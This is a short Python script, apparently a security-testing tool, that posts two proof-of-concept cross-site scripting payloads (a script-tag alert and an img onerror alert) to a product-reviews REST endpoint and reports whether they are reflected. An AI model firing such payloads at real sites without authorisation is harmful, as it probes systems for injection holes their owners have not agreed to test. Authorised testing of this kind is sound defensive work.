import requests

XSS_PAYLOADS = [
    "<script>alert('xss')</script>",
    "<img src=x onerror=alert('xss')>"
]

class XSSTester:
    def __init__(self, base_url):
        self.base = base_url.rstrip("/")
        self.url = f"{self.base}/rest/product/1/reviews"

    def test_xss(self):
        print("[*] Testing XSS...")
        for payload in XSS_PAYLOADS:
            try:
                r = requests.post(self.url, json={"message": payload}, timeout=5)
                if payload in r.text:
                    print("[!] XSS Reflected: ", payload)
                else:
                    print("[*] No reflection for:", payload)
            except Exception as e:
                print("[-] XSS test error:", e)
